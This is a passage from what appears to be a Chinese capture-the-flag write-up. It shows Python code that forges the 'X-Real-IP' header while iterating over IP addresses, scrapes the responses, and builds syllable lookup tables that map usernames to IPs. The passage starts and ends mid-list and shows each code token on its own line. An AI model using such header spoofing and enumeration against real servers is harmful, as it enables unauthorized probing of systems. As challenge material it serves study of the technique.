'Fei'
,
 
'Kon'
,
 
'Nuh'
,
 
'Noa'
,
 
'Cap'
,
 
'Cil'
,
 
'Tan'
,
 
'Jed'
,
 
'Dur'
,
 
'Bol'
,
 
'Sux'
,
 
'Gov'
,
 
'Dev'
,
 
'Teh'
,
 
'Bob'
,
 
'Bal'
,
 
'Pep'
,
 
'Hah'
,
 
'Res'
,
 
'Cai'
,
 
'Gas'
,
 
'Qiu'
,
 
'Wiz'
,
 
'Pis'
,
 
'Heh'
,
 
'Dil'
,
 
'Yer'
,
 
'Gon'
,
 
'Nis'
,
 
'Fiu'
,
 
'Ber'
,
 
'Gan'
,
 
'Bak'
,
 
'Fud'
,
 
'Cog'
,
 
'Zim'
,
 
'Doa'
,
 
'Bos'
,
 
'Hen'
,
 
'Hes'
,
 
'Dub'
,
 
'Web'
,
 
'Lol'
,
 
'Zoo'
,
 
'Vag'
,
 
'Lep'
,
 
'Vin'
,
 
'Cep'
,
 
'Sow'
,
 
'Naw'
,
 
'Mee'
,
 
'Vir'
,
 
'Jae'
,
 
'Lic'
,
 
'Gah'
,
 
'Wax'
,
 
'Zap'
,
 
'Bur'
,
 
'Civ'
,
 
'Tag'
,
 
'Led'
,
 
'Boe'
,
 
'Cin'
,
 
'You'
,
 
'Daf'
,
 
'Beg'
,
 
'Xan'
,
 
'Wix'
,
 
'Nun'
,
 
'Yap'
,
 
'Bai'
,
 
'Cox'
,
 
'Sur'
,
 
'Fet'
,
 
'Moj'
,
 
'Lau'
,
 
'Dis'
,
 
'Mat'
,
 
'Rid'
,
 
'Mal'
,
 
'Ris'
,
 
'Uis'
,
 
'Hib'
,
 
'Vie'
,
 
'But'
]

third
=
[
'Ser'
,
 
'Dea'
,
 
'Jac'
,
 
'Way'
,
 
'Cio'
,
 
'Tie'
,
 
'Tun'
,
 
'Goa'
,
 
'Sap'
,
 
'Fan'
,
 
'Jor'
,
 
'Pit'
,
 
'Gor'
,
 
'Son'
,
 
'Mun'
,
 
'Dan'
,
 
'Veg'
,
 
'Wel'
,
 
'Sev'
,
 
'Jeb'
,
 
'Gio'
,
 
'Ceu'
,
 
'Bib'
,
 
'Cif'
,
 
'Bug'
,
 
'Zan'
,
 
'Mec'
,
 
'Rob'
,
 
'Lao'
,
 
'Hew'
,
 
'Quo'
,
 
'Hor'
,
 
'Foe'
,
 
'Mak'
,
 
'Hol'
,
 
'Fil'
,
 
'Cam'
,
 
'Nur'
,
 
'Vet'
,
 
'Yea'
,
 
'Yup'
,
 
'Lot'
,
 
'Jab'
,
 
'Goo'
,
 
'Soy'
,
 
'Pay'
,
 
'Hoe'
,
 
'Dud'
,
 
'Qos'
,
 
'Boa'
,
 
'Ceb'
,
 
'Lug'
,
 
'Nic'
,
 
'Rai'
,
 
'Nap'
,
 
'Sem'
,
 
'Rue'
,
 
'Bah'
,
 
'Sez'
,
 
'Jib'
,
 
'Ual'
,
 
'Mus'
,
 
'Cip'
,
 
'Cir'
,
 
'Yan'
,
 
'Div'
,
 
'Bor'
,
 
'War'
,
 
'Don'
,
 
'Tug'
,
 
'Tuk'
,
 
'Maj'
,
 
'Hae'
,
 
'Rui'
,
 
'Git'
,
 
'Gil'
,
 
'Lab'
,
 
'Med'
,
 
'Mag'
,
 
'Dui'
,
 
'Ruv'
,
 
'Raw'
,
 
'Sol'
,
 
'Foy'
,
 
'Sib'
,
 
'Sub'
,
 
'Moz'
,
 
'Ras'
,
 
'Mil'
,
 
'Rem'
,
 
'Nix'
,
 
'Dom'
,
 
'Ban'
,
 
'Zeb'
,
 
'Woo'
,
 
'Pus'
,
 
'Mau'
,
 
'Boi'
,
 
'Ped'
,
 
'Kee'
,
 
'Pop'
,
 
'Mix'
,
 
'Wai'
,
 
'Gun'
,
 
'Ley'
,
 
'Cee'
,
 
'Bok'
,
 
'Fao'
,
 
'Sul'
,
 
'Zac'
,
 
'Siu'
,
 
'Jan'
,
 
'Sai'
,
 
'Ged'
,
 
'Pau'
,
 
'Cop'
,
 
'Les'
,
 
'Suu'
,
 
'Dir'
,
 
'Var'
,
 
'Wap'
,
 
'Tai'
,
 
'Wah'
,
 
'Rei'
,
 
'Pas'
,
 
'Bat'
,
 
'Cas'
,
 
'Fad'
,
 
'Joe'
,
 
'Nir'
,
 
'Fem'
,
 
'Hai'
,
 
'Tal'
,
 
'Wea'
,
 
'Rok'
,
 
'Hoa'
,
 
'Goh'
,
 
'Hof'
,
 
'Nos'
,
 
'Roy'
,
 

'Nem'
,
 
'Bel'
,
 
'Yui'
,
 
'Wor'
,
 
'Neb'
,
 
'Tot'
,
 
'Luv'
,
 
'Yun'
,
 
'Lil'
,
 
'Doc'
,
 
'Lai'
,
 
'Hem'
,
 
'Kew'
,
 
'Lay'
,
 
'Nik'
,
 
'Gus'
,
 
'Hoh'
,
 
'Fix'
,
 
'Cup'
,
 
'Fer'
,
 
'Deo'
,
 
'Coy'
,
 
'Jer'
,
 
'Luc'
,
 
'Gif'
,
 
'Cou'
,
 
'Dob'
,
 
'Dow'
,
 
'Hum'
,
 
'Hom'
,
 
'Nan'
,
 
'Dot'
,
 
'Den'
,
 
'Yeh'
,
 
'Ces'
,
 
'Jak'
,
 
'Nei'
,
 
'Rag'
,
 
'Dar'
,
 
'Pun'
,
 
'Dex'
,
 
'Gee'
,
 
'Nes'
,
 
'Mit'
,
 
'Fos'
,
 
'Sed'
,
 
'Pac'
,
 
'Cic'
,
 
'Toi'
,
 
'Raz'
,
 
'Tok'
,
 
'Did'
,
 
'Rik'
,
 
'Hit'
,
 
'Kam'
,
 
'Hiv'
,
 
'Jut'
,
 
'Tee'
,
 
'Pod'
,
 
'Gir'
,
 
'Sax'
,
 
'Hat'
,
 
'Dab'
,
 
'Nai'
,
 
'Jez'
,
 
'Was'
,
 
'Bon'
,
 
'Kid'
,
 
'Him'
,
 
'Tia'
,
 
'Bin'
,
 
'Wep'
,
 
'Dup'
,
 
'Yue'
,
 
'Maa'
,
 
'Hao'
,
 
'Suv'
,
 
'Ken'
,
 
'Mod'
,
 
'Kan'
,
 
'Moc'
,
 
'Cow'
,
 
'Sex'
,
 
'Ben'
,
 
'Deg'
,
 
'Gaf'
,
 
'Yaw'
,
 
'Luk'
,
 
'Faa'
,
 
'Bow'
,
 
'Ror'
,
 
'Bee'
,
 
'Cob'
,
 
'Loy'
,
 
'Row'
,
 
'Det'
,
 
'Nut'
,
 
'Rah'
,
 
'Coi'
,
 
'Rap'
,
 
'Def'
,
 
'Hie'
,
 
'Tic'
,
 
'Wis'
,
 
'Mew'
,
 
'Dav'
,
 
'Sir'
,
 
'Zoe'
,
 
'Zin'
,
 
'Uac'
,
 
'Rab'
,
 
'Yen'
,
 
'Sip'
,
 
'Nip'
,
 
'Bir'
,
 
'Pak'
,
 
'Kar'
,
 
'Gen'
,
 
'Kea'
,
 
'Sor'
,
 
'Lod'
,
 
'Fas'
,
 
'Sif'
,
 
'Zag'
,
 
'Rea'
,
 
'Wed'
,
 
'Vex'
,
 
'Lem'
,
 
'Sob'
,
 
'Sue'
,
 
'Lar'
,
 
'Rav'
,
 
'Sou'
,
 
'Bev'
,
 
'Kek'
,
 
'Kol'
,
 
'Rae'
,
 
'Map'
,
 
'Dah'
,
 
'Pee'
,
 
'Tam'
,
 
'Loc'
,
 
'Boc'
,
 

'Coz'
,
 
'Ful'
,
 
'Paz'
,
 
'Hop'
,
 
'Bui'
,
 
'Ref'
,
 
'Coo'
,
 
'Rez'
,
 
'Seq'
,
 
'Lou'
,
 
'Hon'
,
 
'Leo'
,
 
'Bis'
,
 
'Dia'
,
 
'Hui'
,
 
'Mai'
,
 
'Pez'
,
 
'Boy'
,
 
'Rog'
,
 
'Dac'
,
 
'Tut'
,
 
'Rut'
,
 
'Cuz'
,
 
'Now'
,
 
'Nii'
,
 
'Yas'
,
 
'Doj'
,
 
'Saw'
,
 
'Bex'
,
 
'Fom'
]

fourth
=
[
]

while
 current_ip 
is
 
not
 
None
:

 headers 
=
 headers_template
.
copy
(
)

 headers
[
'X-Real-IP'
]
 
=
 current_ip
 
 
try
:

 response 
=
 requests
.
get
(
url
,
 headers
=
headers
)

 
match
 
=
 pattern
.
search
(
response
.
text
)

 
if
 
match
:

 comb
=
match
.
group
(
1
)

 
if
 comb
[
0
:
3
]
 
not
 
in
 first 
and
 comb
[
0
:
3
]
 
not
 
in
 second 
and
 comb
[
0
:
3
]
 
not
 
in
 third 
and
 comb
[
0
:
3
]
 
not
 
in
 fourth
:

 fourth
.
append
(
comb
[
0
:
3
]
)

 
elif
 comb
[
3
:
6
]
 
not
 
in
 first 
and
 comb
[
3
:
6
]
 
not
 
in
 second 
and
 comb
[
3
:
6
]
 
not
 
in
 third 
and
 comb
[
3
:
6
]
 
not
 
in
 fourth
:

 fourth
.
append
(
comb
[
3
:
6
]
)

 
elif
 comb
[
6
:
9
]
 
not
 
in
 first 
and
 comb
[
6
:
9
]
 
not
 
in
 second 
and
 comb
[
6
:
9
]
 
not
 
in
 third 
and
 comb
[
6
:
9
]
 
not
 
in
 fourth
:

 fourth
.
append
(
comb
[
6
:
9
]
)

 
elif
 comb
[
9
:
12
]
 
not
 
in
 first 
and
 comb
[
9
:
12
]
 
not
 
in
 second 
and
 comb
[
9
:
12
]
 
not
 
in
 third 
and
 comb
[
9
:
12
]
 
not
 
in
 fourth
:

 fourth
.
append
(
comb
[
9
:
12
]
)

 
except
 Exception 
as
 e
:

 
print
(
f"Error occurred while processing IP 
{
current_ip
}
: 
{
e
}
"
)

 next_ip 
=
 increment_ip
(
current_ip
)

 
if
 next_ip 
is
 
None
:

 
break

 current_ip 
=
 next_ip

print
(
fourth
)
```

得到最后这个部分的字典

```python
[
'Puc'
,
 
'Maz'
,
 
'Doh'
,
 
'Hun'
,
 
'Cud'
,
 
'Vit'
,
 
'Wer'
,
 
'Hag'
,
 
'Din'
,
 
'Feb'
,
 
'Gui'
,
 
'Rak'
,
 
'Vac'
,
 
'Kim'
,
 
'Pol'
,
 
'Som'
,
 
'Saa'
,
 
'Hac'
,
 
'Xie'
,
 
'Ses'
,
 
'Van'
,
 
'Nef'
,
 
'Mia'
,
 
'Tab'
,
 
'Pid'
,
 
'Ver'
,
 
'Cay'
,
 
'Jog'
,
 
'Jar'
,
 
'Lan'
,
 
'Hex'
,
 
'Soe'
,
 
'Lid'
,
 
'Fip'
,
 
'Wet'
,
 
'Ner'
,
 
'Dey'
,
 
'May'
,
 
'Dua'
,
 
'Dez'
,
 
'Gut'
,
 
'Sag'
,
 
'Kor'
,
 
'Yon'
,
 
'Haa'
,
 
'Par'
,
 
'Fat'
,
 
'Vel'
,
 
'Yum'
,
 
'Wac'
,
 
'Poe'
,
 
'Yes'
,
 
'Rex'
,
 
'Gop'
,
 
'Cit'
,
 
'Val'
,
 
'Xix'
,
 
'Bit'
,
 
'Mig'
,
 
'Mib'
,
 
'Gaa'
,
 
'Sat'
,
 
'Mex'
,
 
'Geo'
,
 
'Doi'
,
 
'Mou'
,
 
'Dol'
,
 
'Joy'
,
 
'Caa'
,
 
'Dix'
,
 
'Nat'
,
 
'Boj'
,
 
'Mad'
,
 
'Pew'
,
 
'Nev'
,
 
'Sas'
,
 
'Rin'
,
 
'Dal'
,
 
'Joo'
,
 
'Vii'
,
 
'Tid'
,
 
'Hap'
,
 
'Sea'
,
 
'Cae'
,
 
'Cab'
,
 
'Nea'
,
 
'Wan'
,
 
'Mem'
,
 
'Nam'
,
 
'Mao'
,
 
'Pov'
,
 
'Pio'
,
 
'Bey'
,
 
'Vas'
,
 
'Jee'
,
 
'Not'
,
 
'Lat'
,
 
'Sud'
,
 
'Bog'
,
 
'Hue'
,
 
'Rio'
,
 
'Got'
,
 
'Liu'
,
 
'Lax'
,
 
'Fec'
,
 
'Duc'
,
 
'Rec'
,
 
'Mas'
,
 
'Cig'
,
 
'Vox'
,
 
'Rov'
,
 
'Pow'
,
 
'Sil'
,
 
'Gac'
,
 
'Pet'
,
 
'Yay'
,
 
'Sad'
,
 
'Ram'
,
 
'Box'
,
 
'Wag'
,
 
'Nin'
,
 
'Lib'
,
 
'Tou'
,
 
'Dae'
,
 
'Tau'
,
 
'Teo'
,
 
'Sod'
,
 
'Hoy'
,
 
'Tip'
,
 
'Cer'
,
 
'Wee'
,
 
'Nov'
,
 
'Keg'
,
 
'Nit'
,
 
'Wok'
,
 
'Hin'
,
 
'Tue'
,
 
'Ron'
,
 
'Roi'
,
 
'Vos'
,
 
'Sao'
,
 
'Kia'
,
 
'Tix'
,
 
'Mip'
,
 
'Cub'
,
 
'Nah'
,
 
'Hot'
,
 
'Wic'
,
 
'Yar'
,
 
'Sic'
,
 
'Sar'
,
 
'Kok'
,
 
'Fee'
,
 
'Yuk'
,
 
'Hoo'
,
 
'Hei'
,
 
'Dap'
,
 
'Cen'
,
 
'Las'
,
 
'Guy'
,
 
'Jon'
,
 
'His'
,
 
'Moo'
,
 
'Roz'
,
 
'Fac'
,
 
'Fir'
,
 
'Ham'
,
 
'Rad'
,
 
'Foi'
,
 
'Sof'
,
 
'Poo'
,
 
'Toa'
,
 
'Kos'
,
 
'Sei'
,
 
'Dof'
,
 
'Get'
,
 
'Bap'
,
 
'Kes'
,
 
'Die'
,
 
'Dad'
,
 
'Pea'
,
 
'Nus'
,
 
'Tit'
,
 
'Ros'
,
 
'Nay'
,
 
'Moa'
,
 
'Zen'
,
 
'Mam'
,
 
'Heb'
,
 
'Fab'
,
 
'Rib'
,
 
'Cao'
,
 
'Hey'
,
 
'Wot'
,
 
'Soo'
,
 
'Kai'
,
 
'Cem'
,
 
'Rom'
,
 
'Uaw'
,
 
'Zed'
,
 
'Noi'
,
 
'Sab'
,
 
'Tes'
,
 
'Gob'
,
 
'Jax'
,
 
'Nob'
,
 
'Bao'
,
 
'Tos'
,
 
'Tor'
,
 
'Mep'
,
 
'Pan'
,
 
'Har'
,
 
'Guv'
,
 
'Foa'
,
 
'Nih'
,
 
'Cim'
,
 
'Pig'
,
 
'Jot'
,
 
'Sop'
,
 
'Duh'
,
 
'Jia'
,
 
'Nil'
,
 
'Fib'
,
 
'Kei'
,
 
'Gad'
,
 
'Toy'
,
 
'Pim'
,
 
'Gel'
,
 
'Cet'
,
 
'Hal'
,
 
'Wen'
,
 
'Yah'
,
 
'Nup'
,
 
'Jai'
,
 
'Paw'
,
 
'Pos'
,
 
'Qed'
,
 
'Tel'
,
 
'Gay'
,
 
'Liv'
,
 
'Bus'
,
 
'Fop'
,
 
'Pia'
,
 
'Miu'
,
 
'Ked'
,
 
'Fea'
,
 
'Fob'
,
 
'Sel'
,
 
'Miz'
,
 
'Lor'
,
 
'Tay'
,
 
'Pot'
,
 
'Tac'
,
 
'Wei'
,
 
'Mug'
,
 
'Dat'
,
 
'Wal'
,
 
'How'
,
 
'Yow'
,
 
'Pax'
]
```

接下来就是简单的查表，根据用户名算ip了

```python
import
 ipaddress
first
=
[
'Nod'
,
 
'Tap'
,
 
'Liz'
,
 
'Mel'
,
 
'Fig'
,
 
'Rif'
,
 
'Rip'
,
 
'Pud'
,
 
'Foo'
,
 
'Haw'
,
 
'Wef'
,
 
'Kel'
,
 
'Gat'
,
 
'Hod'
,
 
'Mom'
,
 
'Lin'
,
 
'Fez'
,
 
'Rua'
,
 
'Fay'
,
 
'Pat'
,
 
'Ned'
,
 
'Taz'
,
 
'Sid'
,
 
'Mic'
,
 
'Nom'
,
 
'Hab'
,
 
'Rug'
,
 
'Men'
,
 
'Nok'
,
 
'Fun'
,
 
'Pox'
,
 
'Red'
,
 
'Jah'
,
 
'Tet'
,
 
'Hip'
,
 
'Tem'
,
 
'Bad'
,
 
'Mir'
,
 
'Taj'
,
 
'Maf'
,
 
'Rac'
,
 
'Zia'
,
 
'Hea'
,
 
'Fis'
,
 
'Dem'
,
 
'Bim'
,
 
'Gow'
,
 
'Hub'
,
 
'Job'
,
 
'Nex'
,
 
'Jas'
,
 
'Lie'
,
 
'Sim'
,
 
'Poc'
,
 
'Ran'
,
 
'Voa'
,
 
'Gig'
,
 
'Jes'
,
 
'Nie'
,
 
'Lal'
,
 
'Lek'
,
 
'Pen'
,
 
'Cos'
,
 
'Col'
,
 
'Nao'
,
 
'Mop'
,
 
'Bac'
,
 
'Cis'
,
 
'Mor'
,
 
'Vim'
,
 
'Ceo'
,
 
'Gic'
,
 
'Mii'
,
 
'Dep'
,
 
'Len'
,
 
'Few'
,
 
'Lob'
,
 
'Lea'
,
 
'Bec'
,
 
'Mui'
,
 
'Pec'
,
 
'Mab'
,
 
'Her'
,
 
'Tas'
,
 
'Tui'
,
 
'Kun'
,
 
'Vic'
,
 
'Too'
,
 
'Woe'
,
 
'Uav'
,
 
'Dam'
,
 
'Jin'
,
 
'Kaz'
,
 
'Yew'
,
 
'Cid'
,
 
'Jaw'
,
 
'Hay'
,
 
'Gib'
,
 
'Mis'
,
 
'Til'
,
 
'Six'
,
 
'Bot'
,
 
'Guo'
]

second
=
[
'Wim'
,
 
'Het'
,
 
'Fau'
,
 
'Ria'
,
 
'Dio'
,
 
'God'
,
 
'Man'
,
 
'Lim'
,
 
'Fap'
,
 
'Bar'
,
 
'Sot'
,
 
'Uae'
,
 
'Faq'
,
 
'Gum'
,
 
'Doe'
,
 
'Kay'
,
 
'Vol'
,
 
'Bic'
,
 
'Ren'
,
 
'Sox'
,
 
'Ral'
,
 
'Pii'
,
 
'Fol'
,
 
'Noo'
,
 
'Wes'
,
 
'Law'
,
 
'Pic'
,
 
'Zig'
,
 
'Ric'
,
 
'Tad'
,
 
'Pav'
,
 
'Loo'
,
 
'Tea'
,
 
'Koh'
,
 
'Fia'
,
 
'Rep'
,
 
'Soa'
,
 
'Gog'
,
 
'Rim'
,
 
'Nec'
,
 
'Jun'
,
 
'Sus'
,
 
'Roh'
,
 
'Sac'
,
 
'Diy'
,
 
'Gin'
,
 
'Gul'
,
 
'Via'
,
 
'Tec'
,
 
'Mah'
,
 
'Rus'
,
 
'Cal'
,
 
'Wat'
,
 
'Mes'
,
 
'Pam'
,
 
'Sav'
,
 
'Luz'
,
 
'Lac'
,
 
'Jud'
,
 
'Lop'
,
 
'Tub'
,
 
'Lia'
,
 
'Kip'
,
 
'Nau'
,
 
'Loa'
,
 
'Roa'
,
 
'Dos'
,
 
'Nor'
,
 
'Jaz'
,
 
'Fim'
,
 
'Boo'
,
 
'Pad'
,
 
'Duo'
,
 
'Min'
,
 
'Vis'
,
 
'Hux'
,
 
'Cue'
,
 
'Soc'
,
 
'Caw'
,
 
'Rig'
,
 
'Wod'
,
 
'Pag'
,
 
'Tak'
,
 
'Cag'
,
 
'Coe'
,
 
'Lev'
,
 
'Ted'
,
 
'Vax'
,
 
'Peo'
,
 
'Uic'
,
 
'Cus'
,
 
'Huh'
,
 
'Rub'
,
 
'Gia'
,
 
'Raf'
,
 
'Bed'
,
 
'Pei'
,
 
'Sig'
,
 
'Pur'
,
 
'Qin'
,
 
'Dai'
,
 
'Deb'
,
 
'Pof'
,
 
'Neg'
,
 
'Tol'
,
 
'Lux'
,
 
'Jus'
,
 
'Uah'
,
 
'Que'
,
 
'Noe'
,
 
'Lov'
,
 
'Zee'
,
 
'Con'
,
 
'Fey'
,
 
'Soi'
,
 
'Tex'
,
 
'Pin'
,
 
'Kap'
,
 
'Sal'
,
 
'Luo'
,
 
'Tim'
,
 
'Mid'
,
 
'Daw'
,
 
'Had'
,
 
'Gam'
,
 
'Jul'
,
 
'Jie'
,
 
'Wol'
,
 
'Mon'
,
 
'Roc'
,
 
'Rel'
,
 
'Bas'
,
 
'Nou'
,
 
'Reo'
,
 
'Mar'
,
 
'Dao'
,
 
'Niu'
,
 
'Kev'
,
 
'Dee'
,
 
'Wip'
,
 
'Coc'
,
 
'Fes'
,
 
'Rat'
,
 
'Dig'
,
 
'Teu'
,
 
'Mob'
,
 
'Mae'
,
 
'Car'
,
 
'Tux'
,
 
'Dew'
,
 
'Xue'
,
 
'Poi'
,
 
'Sit'
,
 
'Xin'
,
 
'Per'
,
 
'Mos'
,
 
'Top'
,
 
'Gab'
,
 
'Yin'
,
 
'Loi'
,
 
'Jay'
,
 
'Moi'
,
 
'Yeo'
,
 
'Day'
,
 
'Dic'
,
 
'Haq'
,
 
'Dak'
,
 
'Mer'
,
 
'Wii'
,
 
'Pix'
,
 
'Fag'
,
 
'Dog'
,
 
'Por'
,
 
'Nib'
,
 
'Hog'
,
 
'Huw'
,
 
'Voc'
,
 
'Hob'
,
 
'Zep'
,
 
'Neo'
,
 
'Com'
,
 
'Seo'
,
 
'Cur'
,
 
'Mow'
,
 
'Reb'
,
 
'Jim'
,
 
'Noc'
,
 
'Big'
,
 
'Fin'
,
 
'Sek'
,
 
'Fav'
,
 
'Niv'
,
 
'Pom'
,
 
'Pes'
,
 
'Ker'
,
 
'Yao'
,
 
'Coq'
,
 
'Tif'
,
 
'Gem'
,
 
'Cel'
,
 
'Zit'
,
 
'Toc'
,
 
'Jet'
,
 
'Vow'
,
 
'Lon'
,
 
'Rev'
,
 
'Joi'
,
 
'Jem'
,
 
'Wad'
,
 
'Bom'
,
 
'Tar'
,
 
'Pua'
,
 
'Rao'
,
 
'Bio'
,
 
'For'
,
 
'Dec'
,
 
'Win'
,
 
'See'
,
 
'Pup'
,
 
'Mea'
,
 
'Fam'
,
 
'Muh'
,
 
'Doo'
,
 
'Moh'
,
 
'Sam'
,
 
'Maw'
,
 
'Tog'
,
 
'Moe'
,
 
'Tin'
,
 
'Hur'
,
 
'Won'
,
 
'Lox'
,
 
'Poa'
,
 
'Dun'
,
 
'Run'
,
 
'Bil'
,
 
'Vip'
,
 
'Viv'
,
 
'Del'
,
 
'Nae'
,
 
'Zip'
,
 
'Roo'
,
 
'Sum'
,
 
'Leh'
,
 
'Lam'
,
 
'Yoo'
,
 
'Yip'
,
 
'Tow'
,
 
'Pil'
,
 
'Nab'
,
 
'Goi'
,
 
'Gar'
,
 
'Qua'
,
 
'Cor'
,
 
'Hav'
,
 
'Let'
,
 
'Ree'
,
 
'Set'
,
 
'Lee'
,
 
'Cef'
,
 
'Jam'
,
 
'Fal'
,
 
'Daa'
,
 
'Put'
,
 
'Num'
,
 
'Vod'
,
 
'Tis'
,
 
'Cad'
,
 
'Mot'
,
 
'Rit'
,
 
'Lex'
,
 
'Nav'
,
 
'Sia'
,
 
'Lip'
,
 
'Nox'
,
 
'Raj'
,
 
'Pie'
,
 
'Hel'
,
 
'Bam'
,
 
'Fed'
,
 
'Los'
,
 
'Fax'
,
 
'Neh'
,
 

'Jag'
,
 
'Sec'
,
 
'Jap'
,
 
'Sun'
,
 
'Cea'
,
 
'Jug'
,
 
'Sis'
,
 
'Cut'
,
 
'Fit'
,
 
'Fox'
,
 
'Bum'
,
 
'Joh'
,
 
'Lag'
,
 
'Fic'
,
 
'Sae'
,
 
'Gaz'
,
 
'Yuh'
,
 
'Hee'
,
 
'Fae'
,
 
'Caf'
,
 
'Nag'
,
 
'Bay'
,
 
'Ray'
,
 
'Log'
,
 
'Dim'
,
 
'Bag'
,
 
'Gap'
,
 
'San'
,
 
'Sup'
,
 
'Kuo'
,
 
'Wav'
,
 
'Suh'
,
 
'Kal'
,
 
'Tom'
,
 
'Ret'
,
 
'Seb'
,
 
'Wil'
,
 
'Jen'
,
 
'Haz'
,
 
'Cum'
,
 
'Xiv'
,
 
'Pon'
,
 
'Cod'
,
 
'Kit'
,
 
'Biz'
,
 
'Gag'
,
 
'Fen'
,
 
'Leg'
,
 
'Uid'
,
 
'Bod'
,
 
'Peg'
,
 
'Fur'
,
 
'Pip'
,
 
'Vid'
,
 
'Ter'
,
 
'Mol'
,
 
'Yor'
,
 
'Tek'
,
 
'Koo'
,
 
'Sui'
,
 
'Gis'
,
 
'Cia'
,
 
'Jig'
,
 
'Nad'
,
 
'Sin'
,
 
'Wop'
,
 
'Hou'
,
 
'Xii'
,
 
'Mim'
,
 
'Naa'
,
 
'Nia'
,
 
'Fai'
,
 
'Cat'
,
 
'Mio'
,
 
'Vee'
,
 
'Sew'
,
 
'Pal'
,
 
'Bub'
,
 
'Lis'
,
 
'Cac'
,
 
'Bid'
,
 
'Pah'
,
 
'Dip'
,
 
'Goy'
,
 
'Rum'
,
 
'Hoc'
,
 
'Viz'
,
 
'Fog'
,
 
'Tax'
,
 
'Kin'
,
 
'Req'
,
 
'Kik'
,
 
'Coa'
,
 
'Meh'
,
 
'Mum'
,
 
'Lap'
,
 
'Mov'
,
 
'Pir'
,
 
'Bop'
,
 
'Der'
,
 
'Dag'
,
 
'Lei'
,
 
'Jit'
,
 
'Tod'
,
 
'Far'
,
 
'Tig'
,
 
'Tae'
,
 
'Ten'
,
 
'Toe'
,
 
'Sep'
,
 
'Mac'
,
 
'Hua'
,
 
'Vik'
,
 
'Piu'
,
 
'Rar'
,
 
'Hut'
,
 
'New'
,
 
'Pap'
,
 
'Hid'
,
 
'Xia'
,
 
'Hug'
,
 
'Rox'
,
 
'Rey'
,
 
'Meg'
,
 
'Zak'
,
 
'Uas'
,
 
'Dug'
,
 
'Bes'
,
 
'Ton'
,
 
'Lad'
,
 
'Hus'
,
 
'Lew'
,
 
'Jiu'
,
 
'Pub'
,
 
'Buy'
,
 
'Bet'
,
 
'Nog'
,
 
'Yak'
,
 
'Bau'
,
 
'Qol'
,
 
'Yet'
,
 
'Dor'
,
 
'Buh'
,
 
'Baz'
,
 
'Kat'
,
 
'Fei'
,
 
'Kon'
,
 
'Nuh'
,
 
'Noa'
,
 
'Cap'
,
 
'Cil'
,
 
'Tan'
,
 
'Jed'
,
 
'Dur'
,
 
'Bol'
,
 
'Sux'
,
 
'Gov'
,
 
'Dev'
,
 
'Teh'
,
 
'Bob'
,
 
'Bal'
,
 
'Pep'
,
 
'Hah'
,
 
'Res'
,
 
'Cai'
,
 
'Gas'
,
 
'Qiu'
,
 
'Wiz'
,
 
'Pis'
,
 
'Heh'
,
 
'Dil'
,
 
'Yer'
,
 
'Gon'
,
 
'Nis'
,
 
'Fiu'
,
 
'Ber'
,
 
'Gan'
,
 
'Bak'
,
 
'Fud'
,
 
'Cog'
,
 
'Zim'
,
 
'Doa'
,
 
'Bos'
,
 
'Hen'
,
 
'Hes'
,
 
'Dub'
,
 
'Web'
,
 
'Lol'
,
 
'Zoo'
,
 
'Vag'
,
 
'Lep'
,
 
'Vin'
,
 
'Cep'
,
 
'Sow'
,
 
'Naw'
,
 
'Mee'
,
 
'Vir'
,
 
'Jae'
,
 
'Lic'
,
 
'Gah'
,
 
'Wax'
,
 
'Zap'
,
 
'Bur'
,
 
'Civ'
,
 
'Tag'
,
 
'Led'
,
 
'Boe'
,
 
'Cin'
,
 
'You'
,
 
'Daf'
,
 
'Beg'
,
 
'Xan'
,
 
'Wix'
,
 
'Nun'
,
 
'Yap'
,
 
'Bai'
,
 
'Cox'
,
 
'Sur'
,
 
'Fet'
,
 
'Moj'
,
 
'Lau'
,
 
'Dis'
,
 
'Mat'
,
 
'Rid'
,
 
'Mal'
,
 
'Ris'
,
 
'Uis'
,
 
'Hib'
,
 
'Vie'
,
 
'But'
]

third
=
[
'Ser'
,
 
'Dea'
,
 
'Jac'
,
 
'Way'
,
 
'Cio'
,
 
'Tie'
,
 
'Tun'
,
 
'Goa'
,
 
'Sap'
,
 
'Fan'
,
 
'Jor'
,
 
'Pit'
,
 
'Gor'
,
 
'Son'
,
 
'Mun'
,
 
'Dan'
,
 
'Veg'
,
 
'Wel'
,
 
'Sev'
,
 
'Jeb'
,
 
'Gio'
,
 
'Ceu'
,
 
'Bib'
,
 
'Cif'
,
 
'Bug'
,
 
'Zan'
,
 
'Mec'
,
 
'Rob'
,
 
'Lao'
,
 
'Hew'
,
 
'Quo'
,
 
'Hor'
,
 
'Foe'
,
 
'Mak'
,
 
'Hol'
,
 
'Fil'
,
 
'Cam'
,
 
'Nur'
,
 
'Vet'
,
 
'Yea'
,
 
'Yup'
,
 
'Lot'
,
 
'Jab'
,
 
'Goo'
,
 
'Soy'
,
 
'Pay'
,
 
'Hoe'
,
 
'Dud'
,
 
'Qos'
,
 
'Boa'
,
 
'Ceb'
,
 
'Lug'
,
 
'Nic'
,
 
'Rai'
,
 
'Nap'
,
 
'Sem'
,
 
'Rue'
,
 
'Bah'
,
 
'Sez'
,
 
'Jib'
,
 
'Ual'
,
 
'Mus'
,
 
'Cip'
,
 
'Cir'
,
 
'Yan'
,
 
'Div'
,
 
'Bor'
,
 
'War'
,
 
'Don'
,
 
'Tug'
,
 
'Tuk'
,
 
'Maj'
,
 
'Hae'
,
 
'Rui'
,
 
'Git'
,
 
'Gil'
,
 
'Lab'
,
 
'Med'
,
 
'Mag'
,
 
'Dui'
,
 
'Ruv'
,
```
